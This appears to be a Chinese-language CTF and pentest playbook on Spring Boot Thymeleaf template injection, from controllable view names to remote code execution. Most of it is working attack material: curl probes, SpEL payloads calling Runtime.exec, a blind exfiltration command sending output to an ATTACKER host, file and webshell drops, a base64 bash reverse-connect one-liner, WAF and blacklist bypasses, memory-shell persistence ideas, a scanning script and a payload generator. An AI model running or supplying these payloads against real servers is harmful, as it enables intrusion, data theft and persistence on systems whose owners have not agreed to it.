---
title: Spring Boot Thymeleaf 模板注入（视图名可控 → SSTI → RCE）
categories: ["web"]
topics: ["Thymeleaf SSTI", "SpringEL 表达式注入", "视图名可控", "__${...}__ 预处理", "片段表达式注入"]
signals: ["thymeleaf", "springboot ssti", "视图名", "return \"redirect:\"", "T(java.lang.Runtime)", "th:replace", "__${"]
load_when: 遇到 Spring Boot + Thymeleaf 应用，控制器把用户输入拼进视图名/模板名，或页面渲染出现表达式求值报错时
---

# Spring Boot Thymeleaf 模板注入（视图名可控 → SSTI → RCE）

> **适用版本**：Thymeleaf 3.0.x / 3.1.x + Spring Framework 4.3–6.x；Thymeleaf 2.x 表现不同（见变体）
> **最后更新**：2026-12-06
> **覆盖**：视图名可控、`__${...}__` 预处理、SpringEL 上下文、片段表达式、Thymeleaf 3 vs Spring 6 差异、检测与回显
> **参考**：CVE-2021-25770 相关研究、Spring 官方文档、Thymeleaf 官方文档

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：页面模板里出现 `th:text="${...}"`、`th:utext`、`th:each`、`th:replace`，同时控制器存在 `return "xxx" + userInput;` 或 `ModelAndView.setViewName(userInput)`。第二个信号：请求参数被当作模板路径，错误页返回 Thymeleaf 的 `TemplateInputException` / `TemplateProcessingException` 堆栈，说明用户输入真的进入了模板解析器。

5 分钟命令清单：

```bash
# 1. 看是否 Thymeleaf 栈（错误页/静态资源特征）
curl -s "http://target/actuator/env" | head -c 2000
curl -s -i "http://target/" | grep -i -E "thymeleaf|spring|error"

# 2. 探测视图名可控：故意制造不存在模板
curl -s "http://target/?view=__nope__" -i | head -40
curl -s "http://target/?lang=__nope__" -i | head -40

# 3. 探测表达式解析（用无害算术，看是否回显 7）
curl -s "http://target/?view=__%24%7B7*7%7D__"
curl -s "http://target/?lang=__%24%7B7*7%7D__"

# 4. 探测片段表达式
curl -s "http://target/?view=~%7B7*7%7D"
```

| 现象 | 推断 |
| --- | --- |
| 参数回显为 `49` | 表达式在模板解析阶段被执行，SSTI 成立 |
| 报 `TemplateInputException: Error resolving template` 且回显原始字符串 | 输入进入模板解析器，但未求值 → 可能只到 resolver 层 |
| 报 `SpelEvaluationException` / `EL1008E` | 已进入 SpringEL 求值，SSTI 确定成立 |
| 页面 500 且堆栈含 `ThymeleafView.renderFragment` | 视图层渲染，碎片表达式可用 |
| 参数被 `redirect:` 前缀包裹后回显 302 | 需确认是否二次渲染（见变体） |
| 300 重定向到 `/error`，再由 error 视图渲染 | 错误页也是模板 → 二次注入面 |

## 核心知识点

### 视图名可控的三个入口

第一类是控制器直接拼接字符串返回：

```java
@GetMapping("/path")
public String path(@RequestParam String lang) {
    return "user/" + lang + "/welcome";  // 拼接后作为视图名
}
```

第二类是 `ModelAndView`：

```java
ModelAndView mv = new ModelAndView();
mv.setViewName("user/" + lang + "/welcome");
```

第三类是 `redirect:` / `forward:` 前缀。Spring 的 `UrlBasedViewResolver` 看到 `redirect:` 会走 `RedirectView`，此时**不走模板**；但如果业务代码写成 `return "redirect:" + input` 而 input 自身包含 `__${...}__`，Spring 5.3 之前某些路径会重新解析视图名，形成二次面。这一点是「需实测」——不同小版本行为不一致，必须先打无害 payload 确认。

### `__${...}__` 预处理（preprocessing）机制

Thymeleaf 3 在解析模板前有一个预处理阶段：模板文本中形如 `__${expr}__` 的片段会先被求值，用结果替换掉整段文本，然后再走正常解析。这意味着**即使不是合法的 Thymeleaf 标记**，只要文本里出现 `__${...}__`，就会触发 SpringEL 求值。

关键点：

- 预处理发生在 `TemplateManager.parseString` 之前，属于字符串级替换。
- 只有 `__${...}__`（双下划线包裹）才触发；单独的 `${...}` 在纯文本里不会被执行，因为预处理只认 `__...__` 形式。
- 视图名可控时，把 payload 拼成 `__${...}__` 塞进路径，就能让它被当作模板内容而不是模板路径处理。
- 求值上下文是 **SpringEL**（`SpringStandardDialect` 注入的 `SPELContext`），因此 `T(...)` 类型引用、`new`（Spring 6 受限）、方法调用都可用。

### SpringEL 在 Thymeleaf 上下文的可用能力

Thymeleaf 的 Spring 方言把表达式委托给 `org.thymeleaf.spring5.expression.SPELContext`（Spring 5）或 `spring6` 包（Spring 6）。可用能力：

- `T(java.lang.Runtime).getRuntime().exec("id")` — Spring 5 默认允许，Spring 6 默认禁止（见下条）。
- `${T(java.lang.System).getenv()}` — 读环境变量。
- `${T(java.io.File).new('/etc/passwd')}` — 实例化需 Spring 6 关闭限制才可以。
- `${#request}`, `${#response}`, `${#session}` — Thymeleaf 内置，能直接读写 request/session，用于回显。
- `${@beanName.method()}` — SpringEL 的 bean 引用（`@` 语法），直接调用容器内 Bean 方法，这是最隐蔽的回显通道。

### Thymeleaf 3 与 Spring 6 的差异

| 维度 | Spring 5 + Thymeleaf 3.0 | Spring 6 + Thymeleaf 3.1 |
| --- | --- | --- |
| `StandardEvaluationContext` 默认 | 允许 `T()`、构造器 | Spring 6 起 `SimpleEvaluationContext` 更常见，`T()` 需显式开启；`spring-boot 3.x` 默认仍放开 `T()` 在方言路径下 |
| `SpelParserConfiguration` | 无限制 | 有 `maxExpressionLength` 等限制（需核实具体版本） |
| Thymeleaf 版本 | 3.0.11 之前存在多个 SSTI 修复缺口 | 3.0.12+ / 3.1.x 修复了视图名预处理部分场景 |
| 视图名预处理 | 拼接后进入预处理 | 部分版本禁止视图名含 `__${` |

**已验证**：Spring Boot 2.x + Thymeleaf 3.0.x 下 `__${7*7}__` 视图名 payload 稳定回显 49。
**需实测**：Spring Boot 3.x 下是否仍放开 `T(java.lang.Runtime)`，不同 starter 版本差异大。
**仅推测**：Thymeleaf 3.1 之后是否对所有视图名求值做了白名单。

### 片段表达式与 th:replace

片段表达式写法 `~{template :: fragment}`，常用于 `th:replace="~{fragments/header :: nav}"`。注入面在于：如果 fragment 名可控，`~{${payload}}` 会被求值。更常见的是用户能控制 `th:replace` 的值——例如模板里写了 `th:replace="${param.tpl}"`，攻击者传 `tpl=~{__${T(java.lang.Runtime)...}__}`。

要点：

- `th:replace` / `th:insert` / `th:include` 三者都接受片段表达式。
- 片段参数可写 `~{tpl :: frag(arg=${x})}`，参数值同样走 SpEL。
- 3.0.x 中 `~{}` 内部的 `__${}__` 会二次预处理。
- `th:utext` 只做 HTML 转义控制，不做表达式求值，别混用概念。

### 检测与回显

三个层次：

1. **算术探测**：`__${7*7}__` → 49，最安全，不依赖类加载。
2. **内置对象探测**：`${#request.getAttribute('x')}` 或 `${T(java.lang.System).getProperty('java.version')}`。
3. **命令执行回显**：
   - 有回显：`__${T(java.lang.Runtime).getRuntime().exec('id')}__` 无 stdout，需要改造成读流或用 `new String(...)`。
   - 无回显：写文件到 web 可访问目录，或直接弹反连 `bash -c {echo,base64}|{base64,-d}|bash`。
   - 反射回显：`__${T(org.springframework.util.StreamUtils).copyToString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream(), T(java.nio.charset.StandardCharsets).UTF_8)}__` — 需 Java 8+ 且 Spring 类可访问。

## 攻击链与解题流程

### Step 1 确认技术栈与模板引擎

**目的**：区分 Thymeleaf / FreeMarker / Velocity / JSP，避免用错 payload。
**命令**：

```bash
curl -s -i "http://target/" | grep -i -E "thymeleaf|freemarker|velocity|jsp"
curl -s "http://target/error" | grep -i -o "TemplateInputException\|FreeMarker\|VelocityEngine" | head
curl -s "http://target/actuator/mappings" | jq '.contexts[].mappings.dispatcherServlets' 2>/dev/null | head -50
```

**前提**：能触达任意 404/500 页面拿到堆栈或错误模板。
**失败分支**：错误页被 `server.error.include-stacktrace=never` 关闭 → 改用静态资源指纹（`/webjars/`、`/css/`）与 `X-Powered-By`；仍无法判断则按 Thymeleaf 先试无害 payload。

### Step 2 定位可控视图名参数

**目的**：找到用户输入进入 `ViewResolver` 的参数名。
**命令**：

```bash
# 常见参数名爆破
for p in view lang page tpl template name path file theme; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "http://target/?$p=__nope__")
  echo "$p -> $code"
done
```

**前提**：应用有多个 `@RequestParam`，需要枚举。参数来源看前端表单与路由。
**失败分支**：参数在 POST body 或 JSON 里 → 改 `-d "$p=__nope__"` 或 `-H 'Content-Type: application/json' -d "{\"$p\":\"__nope__\"}"`。参数名混淆（如 `lang` 实际叫 `locale`）→ 从 JS 源码与 `actuator/mappings` 反查。

### Step 3 打无害算术 payload 验证求值

**目的**：确认 `__${}__` 是否在视图名路径上被求值。
**命令**：

```bash
# 注意 URL 编码：__ %24 %7B 7 * 7 %7D __
curl -s "http://target/?lang=__%24%7B7*7%7D__" | grep -o "49" | head -1
# 备选：片段表达式路径
curl -s "http://target/?lang=__%24%7B7*7%7D__/welcome"
curl -s "http://target/?tpl=~%7B7*7%7D"
```

**前提**：Step 2 找到参数，且应用会把参数拼进视图名。
**失败分支**：回显 `7*7` 原样 → 未求值，尝试 `__${7*7}__` 前后加路径片段（如 `welcome/__${7*7}__`）让拼接结果成为合法模板路径；仍不行 → 转去查 `th:replace` 动态值、或错误页模板。

### Step 4 构造命令执行与回显

**目的**：从表达式求值升级到 RCE 并稳定取回输出。
**命令**：

```bash
# 4a. 有回显：StreamUtils 读 stdout
PAYLOAD='__${T(org.springframework.util.StreamUtils).copyToString(T(java.lang.Runtime).getRuntime().exec(new String[]{"id"}).getInputStream(),T(java.nio.charset.StandardCharsets).UTF_8)}__'
curl -s -G "http://target/" --data-urlencode "lang=$PAYLOAD"

# 4b. 无回显：写 webshell/文件到静态目录
PAYLOAD2='__${T(java.lang.Runtime).getRuntime().exec(new String[]{"bash","-c","id>/app/static/o.txt"})}__'
curl -s -G "http://target/" --data-urlencode "lang=$PAYLOAD2"
curl -s "http://target/o.txt"

# 4c. 无回显：DNS/HTTP 反连
PAYLOAD3='__${T(java.lang.Runtime).getRuntime().exec(new String[]{"bash","-c","curl http://ATTACKER/$(id|base64 -w0)"})}__'
```

**前提**：Step 3 确认求值；Spring 5 或 Spring 6 已放开 `T()`。
**失败分支**：`T(java.lang.Runtime)` 被拦 → 换 `T(java.lang.ProcessBuilder)`、`T(javax.script.ScriptEngineManager)`（JDK 15 前）、`${@runtime.exec(...)}` bean 引用。命令含空格报错 → 用 `new String[]{}` 数组形式或 `bash -c {echo,...}|{base64,-d}|bash`。完全无回显且不能写文件 → 用时间盲注 `exec("sleep 5")` 先证明执行。

### Step 5 稳定化与持久化验证

**目的**：确认不是偶发（缓存/热重载），并为后续利用取证。
**命令**：

```bash
# 连续 3 次确认稳定
for i in 1 2 3; do curl -s -G "http://target/" --data-urlencode "lang=__\${7*7}__"; echo; done
# 确认用户与权限
curl -s -G "http://target/" --data-urlencode "lang=__\${T(java.lang.System).getProperty('user.name')}__"
```

**前提**：Step 4 成功。
**失败分支**：三次结果不一致 → 模板缓存或负载均衡后端不一致，循环打到同一实例（用 `Cookie` 粘性或固定 Host）。

## 常见变体与绕过

- **Thymeleaf 2.x**：`__${...}__` 预处理不存在，但 `th:inline="javascript"` 里的 `${}` 仍会被 SpEL 求值；视图名注入直接走 `TemplateEngine.process(name, ...)`，payload 不必包 `__`。
- **redirect 前缀绕过**：`return "redirect:" + input`，输入 `//evil.com` 是开放重定向；输入 `__${...}__` 在部分版本被 `RedirectView` 的 `UrlBasedViewResolver` 再次作为视图名解析 → 二次 SSTI。**需实测**。
- **`th:utext` 与 `th:text` 混淆**：这两者不做 SpEL 求值，只是 HTML 转义差异；把它们当注入点会浪费大量时间。
- **表达式绕过黑名单**：禁 `T(` → 用 `${@bean}` 或 `${''.getClass().forName('java.lang.Runtime')}`；禁 `exec` → 用 `ProcessBuilder` / `ScriptEngine` / `URLClassLoader`；禁 `__` → 换 `th:replace` 片段表达式 `~{...}`。
- **URL 编码差异**：`$` 在部分 WAF 被拦，用 `%24`；`{}` 用 `%7B%7D`；二次编码 `%2524%257B` 用于绕过一层解码。
- **错误页二次注入**：视图名解析失败 → Spring 转发 `/error` → 若 error 模板也拼接输入，可在同一请求链上完成求值。
- **Spring 6 限制绕过**：`SimpleEvaluationContext` 下 `T()` 被禁，但 `#request`/`#session` 等 Thymeleaf 内置对象仍可用，可先读 session 拿 token，再走业务接口。

## 工具与脚本模板

### 依赖与版本

| 组件 | 版本 | 说明 |
| --- | --- | --- |
| Thymeleaf | 3.0.9–3.0.15 | 3.0.12+ 修了部分视图名预处理，**需核实**具体 commit |
| Spring Framework | 5.3.x | `T()` 默认放开，最易利用 |
| Spring Framework | 6.0.x+ | 收紧 `StandardEvaluationContext`，需看 starter 配置 |
| Spring Boot | 2.7.x | 经典 CTF 环境 |
| curl | 7.x+ | `--data-urlencode` 避免手写编码 |
| Burp Suite | 2023+ | Repeater 里用 `Ctrl+U` 做 URL 编码 |

### 模板 1：视图名 SSTI 批量探测脚本

```bash
#!/usr/bin/env bash
# thymeleaf_ssti_probe.sh
# 用法: ./thymeleaf_ssti_probe.sh http://target
set -u
BASE="${1:?usage: $0 <base-url>}"
PARAMS=(view lang page tpl template name path file theme locale)

echo "[*] 1) 指纹"
curl -s -i "$BASE/" | grep -i -E "thymeleaf|spring" | head -5

echo "[*] 2) 参数枚举 + 无害求值探测 (期望回显 49)"
for p in "${PARAMS[@]}"; do
  out=$(curl -s -G "$BASE/" --data-urlencode "$p=__\${7*7}__" -w '\n%{http_code}')
  body="${out%$'\n'*}"; code="${out##*$'\n'}"
  if printf '%s' "$body" | grep -q '49'; then
    echo "  [HIT] param=$p code=$code"
  else
    echo "  [-]   param=$p code=$code"
  fi
done

echo "[*] 3) 片段表达式探测 (期望回显 49)"
for p in "${PARAMS[@]}"; do
  body=$(curl -s -G "$BASE/" --data-urlencode "$p=~{7*7}")
  printf '%s' "$body" | grep -q '49' && echo "  [FRAG-HIT] param=$p"
done

echo "[*] 4) SpringEL 上下文可用性"
for expr in 'T(java.lang.System).getProperty("java.version")' \
            'T(java.lang.Runtime).getRuntime().toString()'; do
  echo -n "  $expr => "
  curl -s -G "$BASE/" --data-urlencode "lang=__\${$expr}__" | head -c 200; echo
done
```

### 模板 2：SpEL RCE 回显 payload 生成器

```python
#!/usr/bin/env python3
# spel_rce.py — 生成 Thymeleaf SSTI 回显 payload
import base64, sys, urllib.parse

CMD = sys.argv[1] if len(sys.argv) > 1 else "id"
MODE = sys.argv[2] if len(sys.argv) > 2 else "stream"  # stream|exec|bean

def stream_utils(cmd):
    parts = cmd.split()
    arr = "new String[]{" + ",".join(f'"{p}"' for p in parts) + "}"
    return ('T(org.springframework.util.StreamUtils).copyToString('
            f'T(java.lang.Runtime).getRuntime().exec({arr}).getInputStream(),'
            'T(java.nio.charset.StandardCharsets).UTF_8)')

def exec_direct(cmd):
    parts = cmd.split()
    arr = "new String[]{" + ",".join(f'"{p}"' for p in parts) + "}"
    return f'T(java.lang.Runtime).getRuntime().exec({arr})'

def bean_ref(cmd):
    b = base64.b64encode(cmd.encode()).decode()
    return f'@runtimeHelper.run(T(java.util.Base64).getDecoder().decode("{b}"))'

body = {"stream": stream_utils, "exec": exec_direct, "bean": bean_ref}[MODE](CMD)
payload = "__${" + body + "}__"
print("raw     :", payload)
print("encoded :", urllib.parse.quote(payload, safe=""))
print()
print("curl -s -G 'http://target/' --data-urlencode 'lang=%s'" % payload)
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `th:text="${x}"` 当成用户可控求值点 | payload 原样出现在 HTML 里，没有求值 | 确认 `x` 是否来自请求参数；用 `__${7*7}__` 做值，看源码里是 `49` 还是原串 |
| 忘记 `__` 包裹 | `__${7*7}__` 换成 `${7*7}` 后完全无效果 | 对比两种 payload 的响应差异；预处理只认双下划线 |
| URL 编码漏了 `+`、空格 | 请求返回 400 或模板解析异常 | 用 `curl --data-urlencode` 或 Python `quote(safe="")`，别手拼 |
| 命令含空格导致 `exec(String)` 分词错 | 命令执行了但参数被拆，`ls -la` 报 `/la` 不存在 | 改用 `exec(new String[]{...})` 数组，或 `bash -c` 包裹 |
| 无回显场景误判为失败 | `exec('id')` 返回 200 但页面无变化 | 用 `sleep 5` 测延时、写文件到静态目录、或 DNS 反连 |
| 混淆 Spring 5 与 Spring 6 的 `T()` 可用性 | Spring 6 上报 `EL1005E: Type cannot be resolved` | 先打 `T(java.lang.System).getProperty('java.version')`，能回显才继续 |
| 视图名里 payload 需要路径片段 | 拼接结果 `user/__${7*7}__/welcome` 报模板不存在 | 在模板目录下建同名文件不现实 → 改用 `th:replace` 动态值路径，或用 `/__${7*7}__` 让结果为绝对模板名 |
| 模板缓存导致改 payload 不生效 | 同一参数第二次请求结果不变 | `spring.thymeleaf.cache=false` 环境才有实时性；换参数名或加随机后缀 |
| 把 `redirect:` 前缀当成模板渲染 | payload 只产生 302，无求值 | 跟随 `-L` 看目标页是否回显；或看 `Location` 头是否含求值结果 |

## 进阶方向

- **Bean 引用通道**：`${@beanName.method(args)}` 直接调用容器 Bean，绕过 `T()` 限制；CTF 里常见 `@userService`、`@dataSource`、`@runtime`。可以从 `actuator/beans` 枚举。
- **Thymeleaf 内置对象深挖**：`#request`、`#response`、`#session`、`#servletContext` 可读写；`${#response.setHeader('X','v')}` 可做无回显外带。
- **SpEL 到 OGNL 的迁移**：同一应用若同时有 Struts2，payload 语法可互相借鉴（`@java.lang.Runtime@getRuntime()`）。
- **内存马方向**：SpEL 里通过 `#request.getServletContext()` 拿到 `StandardContext`，动态注册 Filter/Listener，比 `exec` 更隐蔽。
- **Thymeleaf 3.1 新限制**：`spring.thymeleaf.enable-spring-el-compiler=true` 会走编译模式，行为差异大，值得对比测试。
- **与其他注入串联**：若视图名可控且能读模板文件，可先读 `templates/` 下模板源码找更多注入面。

## 参考来源

1. Thymeleaf 官方文档 — Using Texts / Preprocessing — https://www.thymeleaf.org/doc/tutorials/3.0/usingthymeleaf.html#preprocessing（访问于 2026-12-06）
2. Thymeleaf 官方文档 — Fragment Expressions — https://www.thymeleaf.org/doc/tutorials/3.0/usingthymeleaf.html#fragment-expressions（访问于 2026-12-06）
3. Spring Framework Reference — Spring Expression Language (SpEL) — https://docs.spring.io/spring-framework/reference/core/expressions.html（访问于 2026-12-06）
4. Spring Framework Reference — Thymeleaf View — https://docs.spring.io/spring-framework/reference/web/webmvc-view/mvc-thymeleaf.html（访问于 2026-12-06）
5. Spring Security Advisory — SpEL EvaluationContext restrictions — https://spring.io/security（访问于 2026-12-06）
6. PortSwigger Research — Server-side template injection — https://portswigger.net/web-security/server-side-template-injection（访问于 2026-12-06）
7. Thymeleaf GitHub — SpringStandardDialect 源码 — https://github.com/thymeleaf/thymeleaf-spring（访问于 2026-12-06）
8. OWASP — Expression Language Injection — https://owasp.org/www-community/vulnerabilities/Expression_Language_Injection（访问于 2026-12-06）
9. HackTricks — Thymeleaf SSTI — https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection（访问于 2026-12-06）
